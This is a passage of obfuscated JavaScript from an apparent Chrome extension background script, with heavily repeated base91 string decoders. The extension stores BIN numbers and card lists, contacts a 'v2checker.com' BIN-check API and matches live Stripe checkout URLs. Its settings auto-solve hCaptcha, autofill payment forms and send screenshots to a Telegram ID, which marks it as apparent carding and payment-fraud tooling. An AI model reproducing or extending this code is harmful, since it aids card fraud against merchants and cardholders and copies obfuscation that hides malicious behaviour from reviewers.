  function callbackFnBackup(callArgumentBackup) {
    var base91Alphabet = 'xISHeWBLZpaQdAhlG(+5&vu4y~^z6_7,!w/igUEObK{kRoMc@n%DT]s#Y9.;*1V}|FX="2P$0JC>?)r3j<mqNt8[:`f',
      encodedText,
      encodedLength,
      outputBytes,
      callArgumentAgain,
      loopCounterNext,
      lastValue,
      charIndex;
    encodedText = "" + (callArgumentBackup || "");
    encodedLength = encodedText.length;
    outputBytes = [];
    callArgumentAgain = 0;
    loopCounterNext = 0;
    lastValue = -1;
    for (charIndex = 0; charIndex < encodedLength; charIndex++) {
      var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
      if (indexofMap === -1) continue;
      if (lastValue < 0) {
        lastValue = indexofMap;
      } else {
        lastValue += indexofMap * 91;
        callArgumentAgain |= lastValue << loopCounterNext;
        loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
        do {
          outputBytes.push(callArgumentAgain & 255);
          callArgumentAgain >>= 8;
          loopCounterNext -= 8;
        } while (loopCounterNext > 7);
        lastValue = -1;
      }
    }
    if (lastValue > -1) {
      outputBytes.push((callArgumentAgain | (lastValue << loopCounterNext)) & 255);
    }
    return callbackFnNext(outputBytes);
  }
  /*
   * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
   */
  function getDecodedString(decodeFn) {
    if (typeof decodedStringCache[decodeFn] === "undefined") {
      return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
    }
    return decodedStringCache[decodeFn];
  }
  Object.defineProperty(callArgumentFifth, "length", {
    ["value"]: callArgumentOther,
    ["configurable"]: false,
  });
  return callArgumentFifth;
}
// ── module state: data: "AUTOHIT" ──
let keywordTag = "",
  emptyList = [],
  keywordTagAlt = "",
  callArgumentNext = false,
  callArgumentVariant = 0,
  callArgumentExtra = 0,
  emptyListAlt = [],
  map = new Map(),
  keywordTagNext = "",
  callArgumentSecond = null,
  autohit = "AUTOHIT",
  loopCounter = 0;
/* 13000 => numeric constant used in the surrounding arithmetic (const loopCounterAlt = 0x32c8;) */
const loopCounterAlt = 0x32c8;
// ── init block: data: "https://v2checker.com", "propaganda_luxury_v2_sec" ──
null;
("https://v2checker.com");
("propaganda_luxury_v2_secret_key");
("pRoP4g4nD4_LuXuRy_V2_3nCrYp710n_k3Y");
("propaganda_luxury_v2_secret_key");
let mapInstance = new Map(),
  mapInstanceAlt = new Map();
// ── module state: data: "https://v2checker.com/ap" ──
const WByKlE = "https://v2checker.com/api/bins";
// ── module state: data: "unknown" ──
let unknown = "unknown",
  set = new Set();
// ── function: chrome.storage.local.get, chrome.storage.local, chrome.storage ──
/*
 * SUMMARY: Issues HTTP requests, then reads and writes extension storage and schedules delayed work and notifies external webhook endpoints. Takes 2 arguments (callback, arg_2_7). Returns computed values.
 */
function loadFromLocalStoreMethod(callback, arg_2_7) {
  if (!arg_2_7) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
     */
    arg_2_7 = function (callArgumentFifth) {
      if (typeof decodedStringCache[callArgumentFifth] === "undefined") {
        return (decodedStringCache[callArgumentFifth] = callback(stringList[callArgumentFifth]));
      }
      return decodedStringCache[callArgumentFifth];
    };
  }
  if (!callback) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
     */
    callback = function (callArgumentFifth) {
      var base91Alphabet =
          '/=]3ZU_D8B+kxhgWXsJc%H"lQ0$iwPSOLvY#M!5mo(uN7C.yR}A;qf2jIzKe)@*F:&E>npGVr{Tdt[a9`|^b4<,?~61',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentOther,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentFifth || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentOther = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentOther |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentOther & 255);
            callArgumentOther >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    };
  }
  fetch(WByKlE, {
    ["method"]: "HEAD",
  })
    .then((callArgumentFifth) => {})
    .catch(
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      (callArgumentFifth) => {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
         */
        function rejectionHandler(callArgumentOther) {
          var base91Alphabet =
              '3PlGadgA&IR#+_q$ob6)B%uvNw7M=`"(^pZ,fxC@kD4/*|E!cy[?9mz~]{0js8WtJH1V.hUSOF<}Q25XT:ir;nYLeK>',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentBackup,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentOther || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentBackup = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentBackup |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentBackup & 255);
                callArgumentBackup >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentBackup | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        }
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
         */
        function getDecodedString(decodeFn) {
          if (typeof decodedStringCache[decodeFn] === "undefined") {
            return (decodedStringCache[decodeFn] = rejectionHandler(stringList[decodeFn]));
          }
          return decodedStringCache[decodeFn];
        }
        console.error("[INIT] BIN_CHECK_API test failed:", callArgumentFifth);
      },
    );
  chrome.storage.local.get(
    ["bins", "cardList", "telegramId", "linked", "linkTime", "paymentHistory", "email"],
    /*
     * SUMMARY: Reads and writes extension storage, then notifies external webhook endpoints. Takes one argument (buildBinsCardList). Returns computed values.
     */
    async (buildBinsCardList) => {
      try {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
         */
        function callbackFnBackup(callArgumentFifth) {
          var base91Alphabet =
              ':x{;]&V4(?`|OQSWwav!X>[jy$EhqA.,^l5R/0cKHU)u8zfrbnsBG1*pIPZ%963<+LegC=Td2#D}i7oF@JNkY_"tMm~',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentOther,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentFifth || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentOther = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentOther |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentOther & 255);
                callArgumentOther >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        }
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
         */
        function getDecodedString(decodeFn) {
          if (typeof decodedStringCache[decodeFn] === "undefined") {
            return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
          }
          return decodedStringCache[decodeFn];
        }
        chrome.storage.local.get(
          [
            "hcaptcha_auto_open",
            "hcaptcha_auto_solve",
            "hcaptcha_click_delay_time",
            "hcaptcha_solve_delay_time",
            "hcaptcha_reload_delay_time",
          ],
          /*
           * SUMMARY: Reads and writes extension storage, then notifies external webhook endpoints. Takes one argument (callArgumentFifth). Returns computed values.
           */
          (callArgumentFifth) => {
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
             */
            function callbackFnAgain(callArgumentOther) {
              var base91Alphabet =
                  '2a*Zf^dADc<quH3$,J.lv4ezQo/WU#)6B|PRj@[SI~`:g_K?Et1r}GNpV{khwb;&T(x>Y9F=X]"y5n70C%!s8ML+miO',
                encodedText,
                encodedLength,
                outputBytes,
                callArgumentBackup,
                loopCounterNext,
                lastValue,
                charIndex;
              encodedText = "" + (callArgumentOther || "");
              encodedLength = encodedText.length;
              outputBytes = [];
              callArgumentBackup = 0;
              loopCounterNext = 0;
              lastValue = -1;
              for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                if (indexofMap === -1) continue;
                if (lastValue < 0) {
                  lastValue = indexofMap;
                } else {
                  lastValue += indexofMap * 91;
                  callArgumentBackup |= lastValue << loopCounterNext;
                  loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                  do {
                    outputBytes.push(callArgumentBackup & 255);
                    callArgumentBackup >>= 8;
                    loopCounterNext -= 8;
                  } while (loopCounterNext > 7);
                  lastValue = -1;
                }
              }
              if (lastValue > -1) {
                outputBytes.push((callArgumentBackup | (lastValue << loopCounterNext)) & 255);
              }
              return callbackFnNext(outputBytes);
            }
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
             */
            function getDecodedString(decodeFn) {
              if (typeof decodedStringCache[decodeFn] === "undefined") {
                return (decodedStringCache[decodeFn] = callbackFnAgain(stringList[decodeFn]));
              }
              return decodedStringCache[decodeFn];
            }
            chrome.storage.local.get(
              [
                "musicEnabled",
                "screenshotEnabled",
                "sendScreenshotsToTelegram",
                "blurEmailInScreenshots",
                "stripeBgColor",
                "screenshotNameFormat",
                "screenshotKeybind",
                "autofillSettings",
                "autofillDelay",
                "dashboardBlurEnabled",
              ],
              /*
               * SUMMARY: Reads and writes extension storage. Takes one argument (callArgumentOther). Returns computed values.
               */
              (callArgumentOther) => {
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
                 */
                function callbackFnMore(callArgumentBackup) {
                  var base91Alphabet =
                      'gfEmUkbViKSM8Y4pj@%[OH;>NP3vWnG0o7ID/2B,`r)Jz6sxAaXwc=<lZh|e!RC?LTtFQd^#*5y_~:u&.}]q$"1{(+9',
                    encodedText,
                    encodedLength,
                    outputBytes,
                    callArgumentAgain,
                    loopCounterNext,
                    lastValue,
                    charIndex;
                  encodedText = "" + (callArgumentBackup || "");
                  encodedLength = encodedText.length;
                  outputBytes = [];
                  callArgumentAgain = 0;
                  loopCounterNext = 0;
                  lastValue = -1;
                  for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                    var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                    if (indexofMap === -1) continue;
                    if (lastValue < 0) {
                      lastValue = indexofMap;
                    } else {
                      lastValue += indexofMap * 91;
                      callArgumentAgain |= lastValue << loopCounterNext;
                      loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                      do {
                        outputBytes.push(callArgumentAgain & 255);
                        callArgumentAgain >>= 8;
                        loopCounterNext -= 8;
                      } while (loopCounterNext > 7);
                      lastValue = -1;
                    }
                  }
                  if (lastValue > -1) {
                    outputBytes.push((callArgumentAgain | (lastValue << loopCounterNext)) & 255);
                  }
                  return callbackFnNext(outputBytes);
                }
                /*
                 * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                 */
                function getDecodedString(decodeFn) {
                  if (typeof decodedStringCache[decodeFn] === "undefined") {
                    return (decodedStringCache[decodeFn] = callbackFnMore(stringList[decodeFn]));
                  }
                  return decodedStringCache[decodeFn];
                }
                const optionsRecord = {
                  ...callArgumentFifth,
                  ...callArgumentOther,
                };
                chrome.storage.local.remove(
                  ["bins", "cardList", "proxyDetails"],
                  /*
                   * SUMMARY: Reads and writes extension storage. Returns computed values.
                   */
                  () => {
                    /*
                     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentBackup). Returns computed values.
                     */
                    function callbackFnLater(callArgumentBackup) {
                      var base91Alphabet =
                          'y7>?$!@<xHe)lG_#8QR=;h9WKqfX5}4s(w3mr1:2d{[B*jvLg]Eb+J`UPc|"t^,&iNITZ6OF.Coak0%D/YpV~SzMnAu',
                        encodedText,
                        encodedLength,
                        outputBytes,
                        callArgumentAgain,
                        loopCounterNext,
                        lastValue,
                        charIndex;
                      encodedText = "" + (callArgumentBackup || "");
                      encodedLength = encodedText.length;
                      outputBytes = [];
                      callArgumentAgain = 0;
                      loopCounterNext = 0;
                      lastValue = -1;
                      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                        if (indexofMap === -1) continue;
                        if (lastValue < 0) {
                          lastValue = indexofMap;
                        } else {
                          lastValue += indexofMap * 91;
                          callArgumentAgain |= lastValue << loopCounterNext;
                          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                          do {
                            outputBytes.push(callArgumentAgain & 255);
                            callArgumentAgain >>= 8;
                            loopCounterNext -= 8;
                          } while (loopCounterNext > 7);
                          lastValue = -1;
                        }
                      }
                      if (lastValue > -1) {
                        outputBytes.push((callArgumentAgain | (lastValue << loopCounterNext)) & 255);
                      }
                      return callbackFnNext(outputBytes);
                    }
                    /*
                     * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
                     */
                    function getDecodedString(decodeFn) {
                      if (typeof decodedStringCache[decodeFn] === "undefined") {
                        return (decodedStringCache[decodeFn] = callbackFnLater(stringList[decodeFn]));
                      }
                      return decodedStringCache[decodeFn];
                    }
                    chrome.storage.local.set(optionsRecord);
                  },
                );
              },
            );
          },
        );
        keywordTag = buildBinsCardList.bins ? buildBinsCardList.bins.join("\n") : "";
        emptyList = buildBinsCardList.cardList || [];
        keywordTagAlt = buildBinsCardList.telegramId || "";
        callArgumentNext = buildBinsCardList.linked || false;
        callArgumentVariant = buildBinsCardList.linkTime || 0;
        keywordTagNext = buildBinsCardList.email || "";
        callArgumentExtra = 0;
        emptyListAlt = buildBinsCardList.paymentHistory || [];
        computedNumber = [keywordTag, emptyList];
        new oAanbjn("PPx9wy", "TxnLjrmeO9", "8AN4eLGiRG").yLv52Hb6rp;
      } catch (caughtError) {
        console.error("Error during initialization:", caughtError);
      }
    },
  );
  callbackFnSecond();
  /* 1000 => delay in milliseconds */
  setTimeout(() => {
    loadFromLocalStoreIncognito();
  }, 1000);
}
/*
 * SUMMARY: Builds regular expressions. Takes 3 arguments (callArgumentFifth, callback, arg_3_4). Returns computed values.
 */
function W16S6N(callArgumentFifth, callback, arg_3_4) {
  if (!arg_3_4) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
     */
    arg_3_4 = function (callArgumentOther) {
      if (typeof decodedStringCache[callArgumentOther] === "undefined") {
        return (decodedStringCache[callArgumentOther] = callback(stringList[callArgumentOther]));
      }
      return decodedStringCache[callArgumentOther];
    };
  }
  if (!callback) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentOther). Returns computed values.
     */
    callback = function (callArgumentOther) {
      var base91Alphabet =
          'Z}i&H9[p"nq$W).gN`ylDrxb*G?_BwL<USJ0M],ETj~|#Ys2I46%V;d@{o5OPh1R^!=v(/Atu7Ka>c8QeCF:Xmkf+z3',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentBackup,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentOther || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentBackup = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentBackup |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentBackup & 255);
            callArgumentBackup >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentBackup | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    };
  }
  const someMap = [
    new RegExp("^https:\\/\\/.*\\/cs_live_.*", ""),
    new RegExp("^https:\\/\\/buy\\.stripe\\.com\\/.*$", ""),
  ];
  return someMap.some((test) => {
    return test.test(callArgumentFifth);
  });
}
/* 60000 => numeric constant used in the surrounding arithmetic (const callArgumentThird = 0xea60;) */
const callArgumentThird = 0xea60;
setInterval(() => {
  callbackFnSecond();
}, callArgumentThird);
// ── function: chrome.proxy.settings.get, chrome.proxy.settings, chrome.proxy ──
/*
 * SUMMARY: Runs a block of module logic. Takes 2 arguments (callback, arg_2_8). Returns computed values.
 */
function callbackFnSecond(callback, arg_2_8) {
  if (!arg_2_8) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
     */
    arg_2_8 = function (callArgumentFifth) {
      if (typeof decodedStringCache[callArgumentFifth] === "undefined") {
        return (decodedStringCache[callArgumentFifth] = callback(stringList[callArgumentFifth]));
      }
      return decodedStringCache[callArgumentFifth];
    };
  }
  if (!callback) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
     */
    callback = function (callArgumentFifth) {
      var base91Alphabet =
          '+fbICmgU%KsW`.>y7}u=$GhY2L9#D,zAS:j4N3[a|Vd0o5*c]RB!qPMZET"Fiw8HX/6?p)~xtvlJQ(<^&O_r1@e;kn{',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentOther,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentFifth || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentOther = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentOther |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentOther & 255);
            callArgumentOther >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    };
  }
  chrome.proxy.settings.get(
    {
      ["incognito"]: false,
    },
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (levelofcontrol). Returns computed values.
     */
    function (levelofcontrol) {
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
       */
      function callbackFnBackup(callArgumentFifth) {
        var base91Alphabet =
            'A178=%<!`(|&w30v:+~}2_?.9$[y,{;#"u)]^DkzFcYEVgZOBdmKJGUlWspiHLoRPefSMXInCrNQtTjaqhb64@x>5/*',
          encodedText,
          encodedLength,
          outputBytes,
          callArgumentOther,
          loopCounterNext,
          lastValue,
          charIndex;
        encodedText = "" + (callArgumentFifth || "");
        encodedLength = encodedText.length;
        outputBytes = [];
        callArgumentOther = 0;
        loopCounterNext = 0;
        lastValue = -1;
        for (charIndex = 0; charIndex < encodedLength; charIndex++) {
          var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
          if (indexofMap === -1) continue;
          if (lastValue < 0) {
            lastValue = indexofMap;
          } else {
            lastValue += indexofMap * 91;
            callArgumentOther |= lastValue << loopCounterNext;
            loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
            do {
              outputBytes.push(callArgumentOther & 255);
              callArgumentOther >>= 8;
              loopCounterNext -= 8;
            } while (loopCounterNext > 7);
            lastValue = -1;
          }
        }
        if (lastValue > -1) {
          outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
        }
        return callbackFnNext(outputBytes);
      }
      /*
       * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
       */
      function getDecodedString(decodeFn) {
        if (typeof decodedStringCache[decodeFn] === "undefined") {
          return (decodedStringCache[decodeFn] = callbackFnBackup(stringList[decodeFn]));
        }
        return decodedStringCache[decodeFn];
      }
      const unknownAlias = unknown;
      if (levelofcontrol.levelOfControl === "controlled_by_this_extension") {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
         */
        function callbackFnAgain(callArgumentFifth) {
          var base91Alphabet =
              'LuYmGV_7vW$D{aTq#5.HgsI9`4flRk;1|wd6"Ft*+A:bQME,i2yrBeCJ~!Xn0]jKxo/NO@83SPU^)c%pZ<(>=?[&z}h',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentOther,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentFifth || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentOther = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentOther |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentOther & 255);
                callArgumentOther >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        }
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
         */
        function getDecodedString(decodeFn) {
          if (typeof decodedStringCache[decodeFn] === "undefined") {
            return (decodedStringCache[decodeFn] = callbackFnAgain(stringList[decodeFn]));
          }
          return decodedStringCache[decodeFn];
        }
        unknown = "controlled";
      } else {
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
         */
        function callbackFnAgain(callArgumentFifth) {
          var base91Alphabet =
              'A%0$:uej/(9SJ`R[Q;kxy^K|8I&~h34dWB)?vt,w]F2<rEX}O@pGncoY_g+>CmlM{*"751bPH#zDaN.T6Vq=L!fsUiZ',
            encodedText,
            encodedLength,
            outputBytes,
            callArgumentOther,
            loopCounterNext,
            lastValue,
            charIndex;
          encodedText = "" + (callArgumentFifth || "");
          encodedLength = encodedText.length;
          outputBytes = [];
          callArgumentOther = 0;
          loopCounterNext = 0;
          lastValue = -1;
          for (charIndex = 0; charIndex < encodedLength; charIndex++) {
            var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
            if (indexofMap === -1) continue;
            if (lastValue < 0) {
              lastValue = indexofMap;
            } else {
              lastValue += indexofMap * 91;
              callArgumentOther |= lastValue << loopCounterNext;
              loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
              do {
                outputBytes.push(callArgumentOther & 255);
                callArgumentOther >>= 8;
                loopCounterNext -= 8;
              } while (loopCounterNext > 7);
              lastValue = -1;
            }
          }
          if (lastValue > -1) {
            outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
          }
          return callbackFnNext(outputBytes);
        }
        /*
         * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
         */
        function getDecodedString(decodeFn) {
          if (typeof decodedStringCache[decodeFn] === "undefined") {
            return (decodedStringCache[decodeFn] = callbackFnAgain(stringList[decodeFn]));
          }
          return decodedStringCache[decodeFn];
        }
        if (levelofcontrol.levelOfControl === "controlled_by_other_extensions") {
          unknown = "conflict";
          if (unknownAlias !== "conflict") {
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
             */
            function callbackFnMore(callArgumentFifth) {
              var base91Alphabet =
                  'irWm)Q.d>ynFva?EC*HP8se6~guqlI0,9B_3GKX[Dc@4|xfw5#LR21hZM`:ONUp&zj/=<k];S+o{%t$Tb^(AJ}V!"7Y',
                encodedText,
                encodedLength,
                outputBytes,
                callArgumentOther,
                loopCounterNext,
                lastValue,
                charIndex;
              encodedText = "" + (callArgumentFifth || "");
              encodedLength = encodedText.length;
              outputBytes = [];
              callArgumentOther = 0;
              loopCounterNext = 0;
              lastValue = -1;
              for (charIndex = 0; charIndex < encodedLength; charIndex++) {
                var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
                if (indexofMap === -1) continue;
                if (lastValue < 0) {
                  lastValue = indexofMap;
                } else {
                  lastValue += indexofMap * 91;
                  callArgumentOther |= lastValue << loopCounterNext;
                  loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
                  do {
                    outputBytes.push(callArgumentOther & 255);
                    callArgumentOther >>= 8;
                    loopCounterNext -= 8;
                  } while (loopCounterNext > 7);
                  lastValue = -1;
                }
              }
              if (lastValue > -1) {
                outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
              }
              return callbackFnNext(outputBytes);
            }
            /*
             * SUMMARY: Runs a block of module logic. Takes one argument (decodeFn). Returns computed values.
             */
            function getDecodedString(decodeFn) {
              if (typeof decodedStringCache[decodeFn] === "undefined") {
                return (decodedStringCache[decodeFn] = callbackFnMore(stringList[decodeFn]));
              }
              return decodedStringCache[decodeFn];
            }
            oAanbjn("YXwDMv", "7qzmZZjoGY");
          }
        } else {
          unknown = "not_controlled";
        }
      }
    },
  );
}
// ── function: chrome.tabs.query, chrome.tabs ──
/*
 * SUMMARY: Inspects browser tabs. Takes 2 arguments (callback, arg_2_9). Returns computed values.
 */
function queryTabsConflict(callback, arg_2_9) {
  if (!arg_2_9) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
     */
    arg_2_9 = function (callArgumentFifth) {
      if (typeof decodedStringCache[callArgumentFifth] === "undefined") {
        return (decodedStringCache[callArgumentFifth] = callback(stringList[callArgumentFifth]));
      }
      return decodedStringCache[callArgumentFifth];
    };
  }
  if (!callback) {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
     */
    callback = function (callArgumentFifth) {
      var base91Alphabet =
          '}GLFTWZqstfBMnJNKaDojOklcEI(?e7V;$+y]A5R#vwidp[>8@,Y`g~2b*r1"=!{h_693HC:SX/&UPzm)Q04|^x.%<u',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentOther,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentFifth || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentOther = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentOther |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentOther & 255);
            callArgumentOther >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    };
  }
  if (unknown === "conflict") {
    /*
     * SUMMARY: Runs a block of module logic. Takes one argument (callArgumentFifth). Returns computed values.
     */
    function callbackFnBackup(callArgumentFifth) {
      var base91Alphabet =
          'u&:^_v]/=%d~4wASP;3Mrtek{)}@QmHnY5RK.jaql"BVF|,x+pGCyUzE6Z10obO[WsX8`!Dg7#cfNJh*T92<(iIL?$>',
        encodedText,
        encodedLength,
        outputBytes,
        callArgumentOther,
        loopCounterNext,
        lastValue,
        charIndex;
      encodedText = "" + (callArgumentFifth || "");
      encodedLength = encodedText.length;
      outputBytes = [];
      callArgumentOther = 0;
      loopCounterNext = 0;
      lastValue = -1;
      for (charIndex = 0; charIndex < encodedLength; charIndex++) {
        var indexofMap = base91Alphabet.indexOf(encodedText[charIndex]);
        if (indexofMap === -1) continue;
        if (lastValue < 0) {
          lastValue = indexofMap;
        } else {
          lastValue += indexofMap * 91;
          callArgumentOther |= lastValue << loopCounterNext;
          loopCounterNext += (lastValue & 8191) > 88 ? 13 : 14;
          do {
            outputBytes.push(callArgumentOther & 255);
            callArgumentOther >>= 8;
            loopCounterNext -= 8;
          } while (loopCounterNext > 7);
          lastValue = -1;
        }
      }
      if (lastValue > -1) {
        outputBytes.push((callArgumentOther | (lastValue << loopCounterNext)) & 255);
      }
      return callbackFnNext(outputBytes);
    }
    /*
